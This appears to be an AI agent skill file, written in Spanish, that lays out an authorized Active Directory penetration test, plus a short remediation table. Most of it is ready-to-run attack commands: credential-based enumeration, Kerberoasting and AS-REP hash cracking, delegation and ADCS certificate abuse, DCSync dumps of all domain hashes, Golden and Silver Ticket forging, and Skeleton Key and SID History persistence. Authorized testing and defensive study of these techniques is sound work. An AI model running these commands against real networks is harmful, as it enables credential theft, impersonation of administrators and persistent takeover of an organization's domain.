---
name: realizar-prueba-de-penetracion-en-active-directory
description: Realiza una prueba de penetración enfocada en Active Directory utilizando
  BloodHound, Impacket, Certipy, Rubeus y NetExec para enumerar objetos del dominio,
  descubrir rutas de ataque, explotar debilidades de Kerberos, escalar privilegios
  mediante ADCS/DCSync y demostrar el compromiso del dominio. Úsalo al ejecutar un
  pentest autorizado de AD desde un punto de apoyo de usuario estándar hacia Domain
  Admin o Enterprise Admin.
domain: cybersecurity
subdomain: penetration-testing
tags:
- active-directory
- BloodHound
- Kerberoasting
- Impacket
- DCSync
- ADCS
- compromiso-de-dominio
- escalada-de-privilegios
nist_csf:
- ID.RA-01
- ID.RA-06
- GV.OV-02
- DE.AE-07
mitre_attack:
- T1595
- T1190
- T1059
- T1078
- T1068
---

# Prueba de penetración en Active Directory

## Descripción general

Las pruebas de penetración en Active Directory (AD) apuntan al sistema central de gestión de identidades y accesos utilizado por más del 95% de las empresas de la lista Fortune 500. La prueba identifica configuraciones incorrectas, credenciales débiles, ajustes peligrosos de delegación, plantillas de certificados vulnerables y rutas de ataque que permiten a un atacante escalar desde un usuario estándar del dominio hasta Domain Admin o Enterprise Admin.

## Cuándo utilizarlo

- Al realizar evaluaciones de seguridad que involucren pruebas de penetración en Active Directory
- Al seguir procedimientos de respuesta a incidentes para eventos de seguridad relacionados
- Al ejecutar pruebas de seguridad o actividades de auditoría programadas
- Al validar controles de seguridad mediante pruebas prácticas

## Requisitos previos

- Credenciales de usuario estándar del dominio (punto de partida mínimo)
- Acceso de red a los controladores de dominio (LDAP/389, Kerberos/88, SMB/445, DNS/53)
- Herramientas: BloodHound, Impacket, Certipy, Rubeus, NetExec, Mimikatz
- Máquina de ataque con Kali Linux o Windows con acceso al dominio

## Fase 1 — Enumeración de AD

### Recopilación de información del dominio

```bash
# Basic domain enumeration
netexec smb 10.0.0.5 -u 'testuser' -p 'Password123' -d corp.local --groups
netexec smb 10.0.0.5 -u 'testuser' -p 'Password123' -d corp.local --users

# LDAP enumeration — domain controllers
ldapsearch -x -H ldap://10.0.0.5 -D "testuser@corp.local" -w "Password123" \
  -b "OU=Domain Controllers,DC=corp,DC=local" "(objectClass=computer)" dNSHostName

# Enumerate trust relationships
netexec smb 10.0.0.5 -u 'testuser' -p 'Password123' --trusts

# Enumerate domain password policy
netexec smb 10.0.0.5 -u 'testuser' -p 'Password123' --pass-pol

# Enumerate Group Policy Objects
netexec smb 10.0.0.5 -u 'testuser' -p 'Password123' --gpp-passwords

# Find computers with unconstrained delegation
ldapsearch -x -H ldap://10.0.0.5 -D "testuser@corp.local" -w "Password123" \
  -b "DC=corp,DC=local" "(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))" \
  dNSHostName

# Find users with constrained delegation
ldapsearch -x -H ldap://10.0.0.5 -D "testuser@corp.local" -w "Password123" \
  -b "DC=corp,DC=local" "(&(objectCategory=user)(msds-allowedtodelegateto=*))" \
  sAMAccountName msds-allowedtodelegateto

# Enumerate LAPS
netexec ldap 10.0.0.5 -u 'testuser' -p 'Password123' -d corp.local -M laps
```

### Análisis de rutas de ataque con BloodHound

```bash
# Collect all BloodHound data
bloodhound-python -u 'testuser' -p 'Password123' -d corp.local \
  -ns 10.0.0.5 -c all --zip

# Alternative: SharpHound from Windows
.\SharpHound.exe -c All --zipfilename bloodhound_data.zip

# Start BloodHound
sudo neo4j start
bloodhound --no-sandbox

# Key Cypher queries in BloodHound:
# - Shortest path to Domain Admin
# - Find Kerberoastable users
# - Find AS-REP Roastable users
# - Find users with DCSync rights
# - Find shortest path from owned principals
# - Find computers where Domain Users are local admin
```

### Descubrimiento de cuentas de servicio

```bash
# Find service accounts with SPNs (Kerberoastable)
impacket-GetUserSPNs 'corp.local/testuser:Password123' -dc-ip 10.0.0.5

# Find accounts without Kerberos pre-authentication
impacket-GetNPUsers 'corp.local/' -usersfile domain_users.txt \
  -dc-ip 10.0.0.5 -format hashcat

# Find managed service accounts
ldapsearch -x -H ldap://10.0.0.5 -D "testuser@corp.local" -w "Password123" \
  -b "DC=corp,DC=local" "(objectClass=msDS-GroupManagedServiceAccount)" \
  sAMAccountName msDS-GroupMSAMembership
```

## Fase 2 — Ataques a Kerberos

### Kerberoasting

```bash
# Extract TGS tickets for service accounts
impacket-GetUserSPNs 'corp.local/testuser:Password123' -dc-ip 10.0.0.5 \
  -outputfile kerberoast.txt -request

# Crack with Hashcat (mode 13100 for Kerberos 5 TGS-REP etype 23)
hashcat -m 13100 kerberoast.txt /usr/share/wordlists/rockyou.txt \
  -r /usr/share/hashcat/rules/best64.rule --force

# Targeted Kerberoasting with Rubeus (Windows)
.\Rubeus.exe kerberoast /user:svc_sql /outfile:svc_sql_tgs.txt
```

### AS-REP Roasting

```bash
# Target accounts without pre-authentication
impacket-GetNPUsers 'corp.local/' -usersfile users.txt -dc-ip 10.0.0.5 \
  -outputfile asrep.txt -format hashcat

# Crack AS-REP hashes (mode 18200)
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt
```

### Ataques de delegación de Kerberos

```bash
# Unconstrained delegation — extract TGTs from memory
# If you compromise a host with unconstrained delegation:
.\Rubeus.exe monitor /interval:5 /nowrap
# Force authentication from DC using PrinterBug/SpoolSample
.\SpoolSample.exe DC01.corp.local YOURHOST.corp.local
.\Rubeus.exe ptt /ticket:<base64_ticket>

# Constrained delegation — S4U abuse
impacket-getST 'corp.local/svc_web:WebPass123' -spn 'CIFS/fileserver.corp.local' \
  -dc-ip 10.0.0.5 -impersonate administrator
export KRB5CCNAME=administrator.ccache
impacket-psexec 'corp.local/administrator@fileserver.corp.local' -k -no-pass

# Resource-Based Constrained Delegation (RBCD)
impacket-addcomputer 'corp.local/testuser:Password123' -computer-name 'EVIL$' \
  -computer-pass 'EvilPass123' -dc-ip 10.0.0.5
python3 rbcd.py -delegate-to 'TARGET$' -delegate-from 'EVIL$' \
  -dc-ip 10.0.0.5 'corp.local/testuser:Password123'
impacket-getST 'corp.local/EVIL$:EvilPass123' -spn 'CIFS/target.corp.local' \
  -impersonate administrator -dc-ip 10.0.0.5
```

## Fase 3 — Ataques a ADCS (Active Directory Certificate Services)

```bash
# Enumerate ADCS with Certipy
certipy find -u 'testuser@corp.local' -p 'Password123' -dc-ip 10.0.0.5 \
  -vulnerable -stdout

# ESC1 — Vulnerable certificate template (enrollee can specify SAN)
certipy req -u 'testuser@corp.local' -p 'Password123' \
  -target ca.corp.local -ca CORP-CA \
  -template VulnerableWebServer -upn administrator@corp.local

# Authenticate with the certificate
certipy auth -pfx administrator.pfx -dc-ip 10.0.0.5

# ESC4 — Template ACL misconfiguration
# Modify template to enable ESC1 conditions, then exploit as above

# ESC6 — EDITF_ATTRIBUTESUBJECTALTNAME2 flag on CA
certipy req -u 'testuser@corp.local' -p 'Password123' \
  -target ca.corp.local -ca CORP-CA \
  -template User -upn administrator@corp.local

# ESC8 — NTLM relay to HTTP enrollment endpoint
certipy relay -target 'http://ca.corp.local/certsrv/certfnsh.asp' \
  -template DomainController
```

## Fase 4 — Escalada de privilegios en el dominio

### Ataque DCSync

```bash
# DCSync — extract all domain hashes (requires replication rights)
impacket-secretsdump 'corp.local/domainadmin:DAPass@10.0.0.5' -just-dc

# DCSync specific user
impacket-secretsdump 'corp.local/domainadmin:DAPass@10.0.0.5' \
  -just-dc-user krbtgt

# With Mimikatz (Windows)
mimikatz# lsadump::dcsync /domain:corp.local /user:krbtgt
```

### Golden Ticket

```bash
# Create Golden Ticket (requires krbtgt hash and domain SID)
impacket-ticketer -nthash <krbtgt_nthash> -domain-sid S-1-5-21-... \
  -domain corp.local administrator
export KRB5CCNAME=administrator.ccache
impacket-psexec 'corp.local/administrator@dc01.corp.local' -k -no-pass

# With Mimikatz
mimikatz# kerberos::golden /user:administrator /domain:corp.local \
  /sid:S-1-5-21-... /krbtgt:<hash> /ptt
```

### Silver Ticket

```bash
# Create Silver Ticket for specific service
impacket-ticketer -nthash <service_nthash> -domain-sid S-1-5-21-... \
  -domain corp.local -spn MSSQL/sqlserver.corp.local administrator

export KRB5CCNAME=administrator.ccache
impacket-mssqlclient 'corp.local/administrator@sqlserver.corp.local' -k -no-pass
```

## Fase 5 — Demostración de persistencia

```bash
# Skeleton Key (inject into LSASS — authorized testing only)
mimikatz# privilege::debug
mimikatz# misc::skeleton
# Now any user can authenticate with "mimikatz" as password

# AdminSDHolder persistence
# Add controlled user to AdminSDHolder ACL
# SDProp process propagates ACL to all protected groups every 60 minutes

# SID History injection
# Inject Domain Admin SID into low-privilege user's SID history

# Document all persistence mechanisms and clean up after testing
```

## Hallazgos y remediación

| Hallazgo | CVSS | Remediación |
|---------|------|-------------|
| Cuentas susceptibles a Kerberoasting con contraseñas débiles | 7.5 | Usar gMSA y exigir contraseñas de más de 25 caracteres para cuentas de servicio |
| Delegación sin restricciones en servidores | 8.1 | Eliminar la delegación sin restricciones y usar delegación restringida o RBCD |
| Plantillas ADCS vulnerables (ESC1-ESC8) | 9.8 | Auditar plantillas, eliminar permisos peligrosos y exigir aprobación |
| Permisos DCSync en cuentas que no son DA | 9.8 | Auditar derechos de replicación e implementar un modelo administrativo por niveles |
| LLMNR/NBT-NS habilitados | 8.1 | Deshabilitar mediante GPO |
| Ausencia de LAPS desplegado | 7.2 | Desplegar Windows LAPS para gestionar administradores locales |
| Política débil de contraseñas de dominio | 6.5 | Exigir más de 14 caracteres e implementar políticas granulares de contraseñas |

## Referencias

- BloodHound: https://github.com/BloodHoundAD/BloodHound
- Impacket: https://github.com/fortra/impacket
- Certipy: https://github.com/ly4k/Certipy
- HackTricks AD: https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/index.html
- SpecterOps AD Security: https://specterops.io/blog/
- MITRE ATT&CK: https://attack.mitre.org/
